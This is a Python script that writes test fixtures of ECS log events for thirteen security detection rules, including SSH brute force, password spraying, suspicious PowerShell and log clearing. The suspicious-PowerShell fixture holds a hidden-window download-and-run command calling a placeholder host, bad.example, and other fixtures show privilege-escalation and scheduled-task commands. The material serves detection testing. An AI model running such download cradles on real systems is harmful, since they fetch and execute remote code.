"""Generate the per-rule test fixtures (match.json / no_match.json).

Run once after adding a rule:  python scripts/gen_fixtures.py
Fixtures are committed as static files so tests never depend on this script.
Each fixture is a JSON array of ECS events; aggregation rules get as many
events as needed to cross (or stay under) their threshold.
"""

from __future__ import annotations

import json
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent
FIXTURES = REPO / "tests" / "fixtures"

RULE_IDS = {
    "ssh-brute-force": "0b6c544d-1ff7-4784-b60f-6412241f08c4",
    "password-spraying": "e28f275b-1d61-48c0-98c9-510900655249",
    "new-local-user": "198ae0e8-63ca-437d-91af-36d74f0b8263",
    "user-added-to-privileged-group": "12068438-8aa5-45d7-8c57-f80e222b5353",
    "ssh-root-login": "4541fa37-6eb7-4d2b-8644-b05c585e0d50",
    "sudo-sensitive-command": "6843d755-e9a1-4b25-9e28-2045023478ee",
    "crontab-modified": "0098f08c-c592-4e71-9be3-cf01ac976fcf",
    "suspicious-powershell": "5dec6fed-cde2-414d-a227-028ec61a6655",
    "windows-eventlog-cleared": "f033ce15-de31-494c-8ae4-34db469a9cfa",
    "new-scheduled-task": "f2cae85e-d63d-4222-bc50-7821a8eba2d2",
    "login-after-hours": "c8c89dd4-a852-471f-a936-dc807258a498",
    "port-scan-network": "c9b9edae-2b4e-4b54-8bd2-1f75c170dbfe",
    "network-device-config-change": "25472dbc-f65c-42e6-85c2-bdc2bc054784",
}


def ev(ts: str = "2026-10-31T10:00:00Z", **fields: object) -> dict:
    return {"@timestamp": ts, **fields}


def ssh_failed(user: str, ip: str, port: int, minute: int = 0) -> dict:
    return ev(
        **{
            "@timestamp": f"2026-10-31T10:{minute:02d}:00Z",
            "event": {"action": "ssh_login_failed", "dataset": "linux.auth", "outcome": "failure"},
            "user": {"name": user},
            "source": {"ip": ip, "port": port},
        }
    )


def ssh_ok(user: str, ip: str, hour: int = 10) -> dict:
    return ev(
        **{
            "@timestamp": f"2026-10-31T{hour:02d}:10:00Z",
            "event": {"action": "ssh_login_success", "dataset": "linux.auth", "outcome": "success"},
            "user": {"name": user},
            "source": {"ip": ip, "port": 55123},
        }
    )


def windows(code: str, minute: int = 0, **extra: object) -> dict:
    base = {
        "@timestamp": f"2026-10-31T{extra.pop('hour', 10):02d}:{minute:02d}:00Z",
        "event": {
            "code": code,
            "dataset": "windows.security",
            "provider": "Microsoft-Windows-Security-Auditing",
        },
        "host": {"name": "WIN-LAB01"},
    }
    base.update(extra)
    return base


def net_syslog(message: str, ip: str | None = None, dport: int | None = None) -> dict:
    event: dict = {"dataset": "network.syslog", "action": "syslog_message"}
    fields: dict = {
        "@timestamp": "2026-10-31T11:00:00Z",
        "event": event,
        "host": {"name": "router"},
    }
    if ip:
        fields["source"] = {"ip": ip}
    if dport:
        fields["destination"] = {"port": dport}
    fields["message"] = message
    return fields


def write(slug: str, match: list[dict], no_match: list[dict]) -> None:
    rule_id = RULE_IDS[slug]
    directory = FIXTURES / rule_id
    directory.mkdir(parents=True, exist_ok=True)
    (directory / "match.json").write_text(json.dumps(match, indent=2) + "\n", encoding="utf-8")
    (directory / "no_match.json").write_text(
        json.dumps(no_match, indent=2) + "\n", encoding="utf-8"
    )


def main() -> None:
    # 1. ssh-brute-force: 11 failures same user+source (> 10) vs 4 (below)
    write(
        "ssh-brute-force",
        [ssh_failed("admin", "203.0.113.66", 50000 + i, i) for i in range(11)],
        [ssh_failed("admin", "203.0.113.66", 50000 + i, i) for i in range(4)],
    )

    # 2. password-spraying: 6 distinct users from one IP (> 5) vs 2
    write(
        "password-spraying",
        [ssh_failed(f"user{i}", "198.51.100.77", 60000 + i) for i in range(6)],
        [ssh_failed("user1", "198.51.100.77", 60001), ssh_failed("user2", "198.51.100.77", 60002)],
    )

    # 3. new-local-user
    write(
        "new-local-user",
        [
            ev(
                event={"action": "user_account_created", "dataset": "linux.auth"},
                user={"name": "ghostuser"},
            )
        ],
        [ev(event={"action": "sudo_command", "dataset": "linux.auth"}, user={"name": "dev01"})],
    )

    # 4. user-added-to-privileged-group
    write(
        "user-added-to-privileged-group",
        [
            ev(
                event={"action": "user_group_modified", "dataset": "linux.auth"},
                user={"name": "dev02", "target": {"group": {"name": "sudo"}}},
            )
        ],
        [
            ev(
                event={"action": "user_group_modified", "dataset": "linux.auth"},
                user={"name": "dev02", "target": {"group": {"name": "backup-ops"}}},
            )
        ],
    )

    # 5. ssh-root-login
    write(
        "ssh-root-login",
        [ssh_ok("root", "203.0.113.90")],
        [ssh_ok("dev01", "192.168.1.20")],
    )

    # 6. sudo-sensitive-command
    write(
        "sudo-sensitive-command",
        [
            ev(
                event={"action": "sudo_command", "dataset": "linux.auth"},
                user={"name": "dev01", "effective": {"name": "root"}},
                process={"command_line": "/usr/sbin/usermod -aG sudo dev02"},
            )
        ],
        [
            ev(
                event={"action": "sudo_command", "dataset": "linux.auth"},
                user={"name": "dev01", "effective": {"name": "root"}},
                process={"command_line": "/bin/ls -la /var/log"},
            )
        ],
    )

    # 7. crontab-modified
    write(
        "crontab-modified",
        [ev(event={"action": "crontab_modified", "dataset": "linux.auth"}, user={"name": "root"})],
        [ev(event={"action": "syslog_message", "dataset": "linux.system"})],
    )

    # 8. suspicious-powershell
    write(
        "suspicious-powershell",
        [
            windows(
                "4104",
                event={"code": "4104", "dataset": "windows.security"},
                process={
                    "command_line": "powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://bad.example/a.ps1')"
                },
                message="ScriptBlock log",
            )
        ],
        [
            windows(
                "4104",
                event={"code": "4104", "dataset": "windows.security"},
                process={"command_line": "Get-Process | Sort-Object CPU"},
                message="ScriptBlock log",
            )
        ],
    )

    # 9. windows-eventlog-cleared
    write(
        "windows-eventlog-cleared",
        [windows("1102", message="The audit log was cleared")],
        [windows("4624", message="An account was successfully logged on")],
    )

    # 10. new-scheduled-task
    write(
        "new-scheduled-task",
        [
            windows(
                "4698",
                process={
                    "command_line": "C:\\Windows\\system32\\schtasks.exe"
                    " /create /tn updater /tr cmd.exe"
                },
                message="Scheduled task created",
            )
        ],
        [windows("4624", message="An account was successfully logged on")],
    )

    # 11. login-after-hours (03:00 vs 14:00)
    write(
        "login-after-hours",
        [
            ev(
                **{
                    "@timestamp": "2026-10-31T03:15:00Z",
                    "event": {"action": "logon_success", "dataset": "windows.security", "hour": 3},
                    "user": {"name": "svc-backup"},
                }
            )
        ],
        [
            ev(
                **{
                    "@timestamp": "2026-10-31T14:15:00Z",
                    "event": {"action": "logon_success", "dataset": "windows.security", "hour": 14},
                    "user": {"name": "dev01"},
                }
            )
        ],
    )

    # 12. port-scan-network: 16 distinct ports from one source (> 15) vs 4
    write(
        "port-scan-network",
        [
            net_syslog(
                f"kernel: DROP IN=eth0 SRC=198.51.100.9 DST=192.168.1.10 DPT={1000 + i} PROTO=TCP",
                ip="198.51.100.9",
                dport=1000 + i,
            )
            for i in range(16)
        ],
        [
            net_syslog(
                f"kernel: DROP IN=eth0 SRC=198.51.100.9 DST=192.168.1.10 DPT={1000 + i} PROTO=TCP",
                ip="198.51.100.9",
                dport=1000 + i,
            )
            for i in range(4)
        ],
    )

    # 13. network-device-config-change
    write(
        "network-device-config-change",
        [net_syslog("admin: Configuration changed from console by admin", ip="192.168.1.1")],
        [
            net_syslog(
                "kernel: ACCEPT IN=eth0 SRC=192.168.1.20 DST=192.168.1.1 DPT=443 PROTO=TCP",
                ip="192.168.1.1",
            )
        ],
    )

    print(f"fixtures written to {FIXTURES}")


if __name__ == "__main__":
    main()
